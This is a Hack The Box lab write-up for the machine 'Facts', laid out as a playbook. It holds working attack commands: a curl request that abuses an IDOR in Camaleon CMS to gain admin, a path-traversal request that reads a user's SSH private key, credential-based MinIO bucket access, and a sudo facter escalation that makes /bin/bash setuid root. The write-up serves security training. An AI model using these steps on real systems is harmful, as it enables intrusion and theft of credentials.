# Facts

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CC9D00B3476562EB`
> Repository: momenbasel/htb-writeups
> Original path: machines/easy/Facts/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/easy/Facts/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** easy

## Description

Facts is the first machine of HTB Season 10 (Underground). It features a Ruby on Rails CMS called Camaleon CMS running with a path traversal vulnerability and an IDOR in the admin registration/update flow. Cloud storage credentials harvested from the CMS settings unlock a MinIO bucket holding the user's SSH private key. Root is achieved by abusing sudo facter --custom-dir=, which executes the first .rb script in the supplied directory as root.

## Concept

Facts is the first machine of HTB Season 10 (Underground). It features a Ruby on Rails CMS called Camaleon CMS running with a path traversal vulnerability and an IDOR in the admin registration/update flow. Cloud storage credentials harvested from the CMS settings unlock a MinIO bucket holding the user's SSH private key. Root is achieved by abusing sudo facter --custom-dir=, which executes the first .rb script in the supplied directory as root.

## Objective

Reproduce the documented solution for Facts and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/5 snippets parsed; none executed.

## Indicators

- IDOR on /admin/users/{id} (mass-assignment of role)
- Camaleon CMS v2.9.0 Path Traversal in download_private_file (auth required, critical)
- MinIO / S3-compatible object storage credential extraction
- SSH private key recovery from misconfigured bucket
- sudo facter --custom-dir= Ruby arbitrary file execution
- Hardcoded plaintext cloud storage credentials in CMS settings

## Tools

nmap, curl, python, file

## Phases

### recon: 1. Recon

Add facts.htb to /etc/hosts. Browse the site, locate /admin/register.

```bash
nmap -p- --min-rate=10000 -sV -sC facts.htb
# 22/tcp  ssh
# 80/tcp  nginx -> Camaleon CMS (Ruby on Rails)
```

### exploitation: 2. Foothold via IDOR

Register a low-privilege user. Camaleon's profile-update endpoint allows updating arbitrary attributes for any user (including role). Promote your account to admin:

```bash
curl -X PATCH http://facts.htb/admin/users/1 \
  -H "Cookie: _camaleon_session=" \
  -d "user[role]=admin"
```

### flag_recovery: 3. Path Traversal (User Flag / SSH Key)

With admin access, download_private_file traverses outside the media root: SSH in as the recovered user.

Documented artifact:
GET /admin/media/download_private_file?file=../../../../../home/sherman/.ssh/id_rsa

### lateral_movement: 4. Cloud Storage Pivot

Inside Settings -> General Site -> Filesystem Settings, the CMS is wired to an S3-compatible MinIO bucket with plaintext access key + secret. Use mc or aws s3 --endpoint-url:

```bash
aws --endpoint-url http://facts.htb:9000 s3 ls
aws --endpoint-url http://facts.htb:9000 s3 cp s3://backups/id_rsa -
```

### privilege_escalation: 5. Root via Sudo Facter

facter loads the first .rb file from the custom-dir path with Ruby; running as root means arbitrary code execution as root:

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/facter --custom-dir=*
```

### privilege_escalation: 5. Root via Sudo Facter (command 2)

facter loads the first .rb file from the custom-dir path with Ruby; running as root means arbitrary code execution as root:

```bash
mkdir /tmp/pwn
cat > /tmp/pwn/pwn.rb <<'EOF'
Facter.add(:pwn) { setcode { system("chmod +s /bin/bash") } }
EOF
sudo /usr/bin/facter --custom-dir=/tmp/pwn
/bin/bash -p
# uid=1000(sherman) euid=0(root)
```

## Lessons Learned

- IDOR on role/privilege fields is still common in CMS frameworks - always test mass-assignment.
- Cloud storage credentials in CMS settings are a frequent secrets-in-config sink.
- sudo rules with --custom-dir=* or any * wildcard at the end of a Ruby/Python loader path are RCE-as-root.
- Camaleon CMS path traversal (no CVE assigned at retirement) underscores the value of reading source for new/niche CMS frameworks.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/easy/Facts/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/easy/Facts/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
